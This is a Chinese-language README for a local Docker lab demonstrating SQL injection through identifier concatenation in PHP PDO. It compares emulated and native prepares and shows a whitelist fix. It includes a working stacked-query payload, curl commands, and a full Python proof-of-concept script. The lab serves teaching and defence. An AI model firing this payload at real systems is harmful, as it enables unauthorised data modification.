# PDO 预处理失效靶场

> 三格单变量对照：同一条 payload，只切一个变量。判据只看数据库副产物 `id=2` 的 `name`，不看页面文字、不看 HTTP 状态码。
> 实测环境：PHP 8.1（mysqlnd）+ MariaDB 11.4，宿主机端口 `127.0.0.1:19100`。

## 先看结果

实测输出（`python3 poc/exp.py`，2026-11-27）：

```text
[L1] emulate=true,  标识符拼接     HTTP 200
     异常: (无异常)
     副产物: id2_name=pwned  期望=pwned  OK

[L2] emulate=false, 代码同 L1    HTTP 200
     异常: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
     副产物: id2_name=bob  期望=bob  OK

[L3] emulate=true,  白名单修复     HTTP 200
     异常: (无异常)
     副产物: id2_name=bob  期望=bob  OK

3/3 通过
单变量对照成立：只有 L1 产生了数据库副产物。
```

三关的变量：

- L1 → L2：只改 `ATTR_EMULATE_PREPARES`（true → false），SQL 字符串逐字相同
- L1 → L3：只加标识符白名单，开关保持 true
- 三关的 `MYSQL_ATTR_MULTI_STATEMENTS` 都是 true，保证只有上面那一个变量在动

## 起停

首次需要构建镜像（本机需已有 `php:8.1-apache` tag）。沙箱里 buildx 写不了 `~/.docker/buildx`，把活动记录指到工作区：

```bash
cd /Users/liyuhang/代码库/靶场/pdo-prepare
export BUILDX_CONFIG="$(pwd)/.buildx"
docker build -t pdo-lab-web:8.1 .
```

之后每次启动：

```bash
./up.sh
```

停止（`./down.sh -v` 连库一起删，重跑会重新初始化）：

```bash
./down.sh
```

端口只绑回环，数据库不映射端口：

- `127.0.0.1:19100` → web（三关页面 + 快照/清零接口）
- `db:3306` 只在 compose 内网可达，宿主机够不到

## 手工打一遍

先感受现象，再上脚本。用 `curl -G --data-urlencode` 让它替我们做 URL 编码：

```bash
B=http://127.0.0.1:19100

# 每格前清零，回读确认回到 bob
curl -s "$B/reset.php"

# L1：把 payload 交给 order 参数
curl -sG --data-urlencode "order=name; UPDATE users SET name='pwned' WHERE id=2-- " "$B/l1.php"

# 判据：读数据库，不看页面
curl -s "$B/snapshot.php"
```

实测输出：`{"ok":true,"id2_name":"bob"}` → L1 页面出现「id=2 已被改写」→ `{"id2_name":"pwned",...}`。

同一条 payload 打 L2 / L3，把 URL 里的 `l1.php` 换成 `l2.php` / `l3.php` 即可，记得每格前 `reset.php`：

- L2 页面报 `SQLSTATE[42000] ... 1064`，快照仍是 `bob`
- L3 页面无异常，但 SQL 被白名单降级成 `ORDER BY id`，快照仍是 `bob`

一键回归：

```bash
python3 poc/exp.py
```

## 为什么这样就算「PDO 失效」

`prepare()` 只保护**值**（`:id` 这类占位符）。`$sql = '... ORDER BY ' . $order` 里的 `$order` 在 `prepare()` 被调用之前就已经是 SQL 文本的一部分了，PDO 无从保护它。这是失效的第一层。

第二层是开关：

- `emulate=true`：PDO 在 PHP 侧拼完 SQL，用 `COM_QUERY` 一次性发出。`MYSQL_ATTR_MULTI_STATEMENTS=true` 时服务端会执行分号后的第二条语句，`UPDATE` 落地。
- `emulate=false`：SQL 模板走 `COM_STMT_PREPARE`，MySQL 预处理协议只接受一条语句，第二条被当成语法错误（实测 1064）。

所以 L2 挡住注入靠的不是参数绑定，而是「多语句进不了预处理协议」。把这条区分清楚，才不会误以为「用了 prepare 就安全」。

修复形态在 L3：PDO 没有绑定标识符的 API，表名、列名、`ORDER BY`、`LIMIT` 只能靠白名单映射。

## 原理深挖

上一节只说了「prepare 管不到标识符」，这里把为什么拆到协议层。

### prepare 保护的到底是哪一段

预处理的核心是把 SQL 拆成两半：**模板**和**参数**。参数只能是"值"——
`WHERE id = ?`、`VALUES (?, ?)` 里的问号位置；执行时参数走独立的二进制通道绑定，
服务端不会把它当 SQL 语法解析。

但 `ORDER BY` 后面要的是**标识符**（列名、表名、排序方向），它是语法结构，
不是值。MySQL 的预处理协议没有"绑定标识符"这回事，所以 PDO 也没有对应 API。

看注入发生的时序，问题在第一步就已经埋下：

- `l1.php:15` 取出 `$_GET['order']`
- `l1.php:16` 把它拼进 `$sql` —— 此刻 payload 已经是 SQL 文本的一部分
- `l1.php:22` 才调用 `prepare($sql)` —— 它拿到的是一条已经拼好的完整语句
- `l2.php:15` 的拼接语句与 `l1.php:16` 逐字相同，唯一差别在 `l2.php:20` 的 `connect_db(false)`

所以 prepare 从头到尾没机会保护这段输入。它保护的是"值"，而这里根本没有占位符。

### 两条协议路径

```
emulate=true（L1）

  PHP 侧 quote() 拼参数 → 完整 SQL 字符串（含分号后的第二条语句）
        │
        ▼  COM_QUERY（一条文本报文，可以带多条语句）
  MariaDB 逐条解析执行
        ├─ SELECT ... ORDER BY name       → 正常返回 2 行
        └─ UPDATE users SET name='pwned'  → 副产物落地


emulate=false（L2）

  SQL 模板（$order 已经拼进去了，仍含分号）
        │
        ▼  COM_STMT_PREPARE（协议只接受一条语句）
  MariaDB 在 prepare 阶段解析整条 → 1064 语法错误
        │
        └─ COM_STMT_EXECUTE 根本没机会发出
```

关键点：**L2 挡住注入靠的不是参数绑定，而是多语句进不了预处理协议**。
如果 `$order` 只有一条语句（比如 `name`），L2 照样正常执行——它并没有"识别攻击"，
只是协议不允许在 prepare 里塞第二条语句。

### MULTI_STATEMENTS 的角色

`MYSQL_ATTR_MULTI_STATEMENTS=true` 在三个页面里都开着。它本身不是漏洞开关，
而是为了让 L1/L2 之间只有 `emulate` 一个变量：

- 它给 `COM_QUERY` 路径开了"一次发多条"的许可，L1 的 UPDATE 才能执行
- 它管不到 `COM_STMT_PREPARE` 路径，所以 L2 仍然在协议层失败
- 真实项目里更稳的配置是把它关掉：即使有别处拼了 SQL，多语句也执行不了

### 失效边界

- 值的位置 + 正确绑定 → 安全，两种模式都挡得住
- 标识符位置（表名、列名、`ORDER BY`、`LIMIT`）拼接 → prepare 管不到；能不能进一步执行多语句由 `emulate` 决定
- 转义类绕过（`NO_BACKSLASH_ESCAPES`、GBK 宽字节）→ PHP 8.1 的 mysqlnd 已修，见下一节实测
- 修复组合：标识符走白名单映射 + `emulate=false` + 关掉 `MYSQL_ATTR_MULTI_STATEMENTS`

## PoC 脚本逐段解读

### 命令怎么读

```bash
python3 poc/exp.py
```

- 工具用途：`python3` 是解释器，`poc/exp.py` 是要执行的脚本。纯标准库，不需要装包。
- 参数含义：不带参数时用脚本第 23 行的 `BASE`；`--base` 可以换靶场地址，例如 `--base http://127.0.0.1:19100`。
- 连读成人话：用 Python 跑这个脚本，它会依次清零、打三关、读数据库副产物、打印对照表，最后再清零。

### 真实运行输出

这是实测原样输出，下面每一段讲解都对应到这些行：

```text
payload: name; UPDATE users SET name='pwned' WHERE id=2-- 

[L1] emulate=true,  标识符拼接     HTTP 200
     异常: (无异常)
     副产物: id2_name=pwned  期望=pwned  OK

[L2] emulate=false, 代码同 L1    HTTP 200
     异常: SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; ...
     副产物: id2_name=bob  期望=bob  OK

[L3] emulate=true,  白名单修复     HTTP 200
     异常: (无异常)
     副产物: id2_name=bob  期望=bob  OK

收尾清零: id2_name=bob

3/3 通过
单变量对照成立：只有 L1 产生了数据库副产物。
```

注意 L2 的 HTTP 也是 200——页面 catch 了异常并渲染出来。**状态码在这儿没有鉴别力**，
判据只能是 `snapshot.php` 里的数据库状态。

### 函数总览

按文件里的真实行号，8 个函数一个不漏：

- `http_get` 33~39 行 → 5.1
- `snapshot` 42~45 行 → 5.2
- `json_loads` 48~54 行 → 5.3
- `reset` 57~63 行 → 5.4
- `extract_error` 66~71 行 → 5.5
- `fire` 74~77 行 → 5.6
- `run_case` 80~91 行 → 5.7
- `main` 94~115 行 → 5.8

阅读顺序：先看 5.6 和 5.7（主流程），再看 5.1 / 5.2（取数），
最后看 5.3 / 5.4 / 5.5 / 5.8（辅助与收尾）。

### 先看清数据长什么样

拆代码之前先认住四种数据：

- **payload**（第 24 行）：`name; UPDATE users SET name='pwned' WHERE id=2-- `
  分号前是合法列名，让第一条 SELECT 不报错；分号后是第二条语句；`-- ` 注释掉原 SQL 尾部。
- **实际发出的 HTTP 请求**：`GET /l1.php?order=name%3B+UPDATE+users+SET+name%3D%27pwned%27+WHERE+id%3D2--+`
  分号、等号、单引号都被 `urlencode` 编码，服务端 `$_GET` 会自动解回原文。
- **snapshot.php 的响应**：`{"id2_name":"pwned","users":[...]}`
  脚本只取 `id2_name`，其余字段是给人看的。
- **L2 页面里的错误块**：`<pre class="err">SQLSTATE[42000]: ... 1064 ...</pre>`
  PHP 输出时做了 HTML 转义，脚本要还原才能打印出干净的异常文本。

对应的常量定义（23~30 行原文）：

```python
BASE = "http://127.0.0.1:19100"
PAYLOAD = "name; UPDATE users SET name='pwned' WHERE id=2-- "

CASES = [
    ("L1", "emulate=true,  标识符拼接", "pwned"),
    ("L2", "emulate=false, 代码同 L1", "bob"),
    ("L3", "emulate=true,  白名单修复", "bob"),
]
```

`CASES` 三元组依次是：关卡编号、打印用的说明、期望的副产物。三格共用同一条
`PAYLOAD`，所以"只切一个变量"这件事在代码结构上就被保证。

### 5.1 http_get（33~39 行）

```python
def http_get(path, params=None):
    """发一个 GET，返回 (HTTP 状态码, 响应文本)。超时给 8 秒。"""
    url = BASE + path
    if params:
        url += "?" + urllib.parse.urlencode(params)
    with urllib.request.urlopen(url, timeout=8) as resp:
        return resp.status, resp.read().decode("utf-8", "replace")
```

第 37 行用 `urllib.parse.urlencode` 拼查询串，把 `'`、空格、分号都编码掉；
第 38 行 `urlopen(..., timeout=8)` 发请求；第 39 行把响应字节解成字符串，
遇到非 UTF-8 字节用 `replace` 兜底，不让整个脚本崩掉。

对应输出：每格的 `HTTP 200` 就是这里的 `resp.status`。

### 5.2 snapshot（42~45 行）

```python
def snapshot():
    """读数据库当前状态，只取 id2_name 这个判据位。"""
    _code, body = http_get("/snapshot.php")
    return json_loads(body)["id2_name"]
```

`_code` 前面加下划线表示"这个值我不用"——这是 Python 的常见写法，告诉读代码的人
这里的 HTTP 状态码被有意忽略。第 45 行只取 `id2_name`，其余字段丢掉。

对应输出：`副产物: id2_name=...` 那一行的值。

### 5.3 json_loads（48~54 行）

```python
def json_loads(body):
    """用标准库 json，单独包一层方便出错时看清原文。"""
    import json
    try:
        return json.loads(body)
    except ValueError:
        raise RuntimeError("snapshot.php 返回的不是 JSON: " + body[:200])
```

把 `json.loads` 包一层，解析失败时把响应原文前 200 字符带进异常。
好处是靶场返回非 JSON（比如 PHP 报错页）时能一眼看到原因，而不是一个抽象的
`JSONDecodeError`。

### 5.4 reset（57~63 行）

```python
def reset():
    """清零并回读，确认真的回到 bob 才继续。"""
    _code, body = http_get("/reset.php")
    state = json_loads(body)
    if not state.get("ok") or state.get("id2_name") != "bob":
        raise RuntimeError("清零失败: " + body[:200])
    return snapshot()
```

调 `/reset.php` 后做两道检查：响应里的 `ok` 和 `id2_name` 必须是 `bob`，
然后第 63 行**再用 snapshot 回读一次**。回读不是多余——`reset.php` 自己说成功，
不等于数据库真的改了；snapshot 走的是独立连接，才是真正的判据来源。

对应输出：`收尾清零: id2_name=bob`。

### 5.5 extract_error（66~71 行）

```python
def extract_error(body):
    """从页面里抠出 PDO 异常原文；页面会把 HTML 转义，这里还原。"""
    m = re.search(r'<pre class="err">(.*?)</pre>', body, re.S)
    if not m:
        return "(无异常)"
    return html.unescape(m.group(1)).strip()
```

正则抓页面里的 `<pre class="err">...</pre>`，`html.unescape` 还原转义。
`re.S` 让 `.` 能跨行匹配，因为异常文本里本来就有换行。
抓不到就返回 `(无异常)`。用正则而不是 HTML 解析器，是为了保持零第三方依赖。

对应输出：`异常: (无异常)`（L1 / L3）和 `异常: SQLSTATE[42000] ... 1064 ...`（L2）。

### 5.6 fire（74~77 行）

```python
def fire(level):
    """打一关，返回 (HTTP 状态码, 异常原文)。"""
    code, body = http_get("/" + level.lower() + ".php", {"order": PAYLOAD})
    return code, extract_error(body)
```

把关卡编号拼成 `/l1.php`、`/l2.php`、`/l3.php`，把 payload 作为 `order` 参数发出，
返回状态码和异常文本。三关的 payload 完全相同，这是对照成立的前提。

对应输出：`[L1] ... HTTP 200` 开头那一行。

### 5.7 run_case（80~91 行）

```python
def run_case(level, desc, expected):
    before = reset()
    if before != "bob":
        raise RuntimeError("清零后仍是 " + repr(before))

    code, err = fire(level)
    after = snapshot()
    ok = (after == expected)
    print("[%s] %-24s HTTP %d" % (level, desc, code))
    print("     异常: %s" % err.splitlines()[0][:120])
    print("     副产物: id2_name=%s  期望=%s  %s" % (after, expected, "OK" if ok else "FAIL"))
    return ok
```

一格的完整流程都在这个函数里：

- 第 81 行 `reset()` 清零，第 82 行再确认一次是 `bob`——防止上一轮的 `pwned` 造成假阳性
- 第 85 行 `fire(level)` 打 payload
- 第 86 行 `snapshot()` 读副产物
- 第 87 行 `after == expected` 是**唯一判据**
- 第 88~90 行三段 `print` 正好对应输出里的三行；`%-24s` 是左对齐补空格，
  让三格的说明文字排齐；`err.splitlines()[0][:120]` 只取异常第一行并截短，
  否则 1064 那句完整报错会撑破版面

`expected` 从 `CASES`（26~30 行）传进来，所以三个格子共用同一段代码。

对应输出：从 `[Lx]` 到 `OK` / `FAIL` 的整个小段。

### 5.8 main（94~115 行）

```python
def main():
    global BASE
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--base", default=BASE, help="靶场地址，默认 " + BASE)
    args = ap.parse_args()

    BASE = args.base.rstrip("/")

    print("payload: %s\n" % PAYLOAD)
    results = []
    for level, desc, expected in CASES:
        results.append(run_case(level, desc, expected))
        print()

    # 收尾清零：不把 pwned 留在靶场里，方便下一次手工重打
    final = reset()
    print("收尾清零: id2_name=%s" % final)
    passed = sum(results)
    print("\n%d/%d 通过" % (passed, len(results)))
    if passed != len(results):
        sys.exit(1)
    print("单变量对照成立：只有 L1 产生了数据库副产物。")
```

第 95~100 行处理 `--base`，`global BASE` 是必须的——`http_get` 等函数读的是
模块级变量，不声明就改不到它；第 104~106 行循环三格并收集结果；
第 109 行收尾清零，不把 `pwned` 留在靶场里；第 113~114 行在失败时 `sys.exit(1)`，
让脚本可以被 CI 或其他脚本调用。

对应输出：`3/3 通过` 和最后那句结论。

文件末尾的 `if __name__ == "__main__": main()`（118~119 行）是 Python 的常见入口写法：
直接运行脚本时才执行，被别的文件 `import` 时不会自动跑起来。

### 想自己改从哪下手

- 换 payload：改第 24 行，比如把 `UPDATE` 换成 `INSERT`，记得同步改 `db/init.sql` 里的判据位。
- 加一关：在第 26~30 行 `CASES` 里加一项，并在 `src/` 下加对应页面；`fire()` 会自动按编号拼 URL。
- 换判据字段：`snapshot.php` 返回什么、脚本就读什么；改完要同步 `reset.php` 和 `run_case` 的期望值。
- 换靶场地址：不用改代码，加 `--base http://127.0.0.1:xxxxx`。
- 注意：改了 `exp.py` 的行号后，上面 5.1~5.8 的行号引用要一起更新。

## 我原以为可行、实测被堵死的两条路

这两条是补靶场过程中的错误推理，保留原始结论和实测反证，用来对照复盘。

**错误结论一**：`NO_BACKSLASH_ESCAPES` 模式下 PDO 用 `\'` 转义引号，反斜杠不再被 MySQL 当转义符，所以能逃逸出字符串、堆叠注入。

实测（`probe/quote_probe.php`）：PHP 8.1 的 mysqlnd 会检测这个 sql_mode，自动改用 `''` 双写引号：

```text
mode  : NO_BACKSLASH_ESCAPES
input : 1'; UPDATE users SET name='pwned' WHERE id=1-- 
quote : '1''; UPDATE users SET name=''pwned'' WHERE id=1-- '
```

引号被双写成字面量，注入不成立。

**错误结论二**：GBK 连接下 `0xbf` 加 `\` 组成汉字，能吞掉转义反斜杠，实现宽字节注入。

实测（`probe/gbk_probe.php`）：mysqlnd 在 `0xbf` 前面也补了一个 `\`：

```text
inputhex: 31bf273b2055504441544520...
quotehex: 27315cbf5c273b2055504441544520...
          ^^  ^^    ^^ 0x5c 0xbf 0x5c 0x27 -> \ 转义 0xbf，\' 仍是字面引号
```

同理不成立。这两条在老 PHP / 手写 `mysql_real_escape_string` 的场景里是经典手法，但在 PHP 8.1 的 PDO 上已经被修掉。**所以「PDO 失效」的正确落点是标识符位置和协议层多语句，不是参数转义。**

## 踩过的坑

- `docker compose up` 报 `all predefined address pools have been fully subnetted`：本机 compose 项目太多，默认地址池分完了。compose.yml 里显式指定了 `10.200.0.0/16`。
- buildx 报 `failed to update builder last activity time ... operation not permitted`：沙箱写不了 `~/.docker/buildx`。镜像单独构建 + 把 `BUILDX_CONFIG` 指到工作区，启动脚本不再 `--build`。
- 多语句执行后同一连接再查会报 `2014 Cannot execute queries while there are pending result sets`：第一条 SELECT 的结果集还挂着。页面里 `closeCursor()`，判据查询一律用独立连接。
- 每格前必须 `reset.php` 并回读确认：否则上一轮的 `pwned` 会让 L2 / L3 出现假阳性。

## 目录结构

```text
pdo-prepare/
├── Dockerfile          php:8.1-apache + docker-php-ext-install pdo_mysql
├── compose.yml         web + db，显式子网 10.200.0.0/16
├── up.sh / down.sh     起停
├── db/init.sql         users 表，id=2 是判据位
├── src/
│   ├── common.php      连接开关、快照、清零、页面骨架
│   ├── index.php       首页说明 + 快照
│   ├── l1.php / l2.php / l3.php    三格对照
│   ├── snapshot.php    机读判据
│   ├── reset.php       本地清零端点
│   └── style.css
├── probe/              三条实测探测脚本（错误推理链证据）
├── poc/exp.py          纯标准库一键三格对照
└── README.md
```

## 边界

只在本地回环、自建容器里做。`reset.php` 是靶场管理端点，真实系统里绝不能有。不要把这个 payload 指向任何未授权的系统。
